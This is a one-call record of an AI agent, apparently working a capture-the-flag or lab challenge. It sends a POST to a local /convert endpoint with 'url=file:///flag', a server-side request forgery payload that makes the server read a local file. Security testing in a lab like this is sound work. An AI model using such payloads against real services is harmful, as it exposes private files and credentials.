# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, fallback to sequential if batch fails","directly_call_identifier":"ssrf_flag_batch_enum","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32838/convert\", \"method\": \"POST\", \"post-params\": \"url=file:///flag\", \"redirect-times\": 0, \"show-request\": \"yes\", \"timeout\": 10}","next_movements":[{"id":"ssrf_flag_path_enum","op":"doing"}]}
```

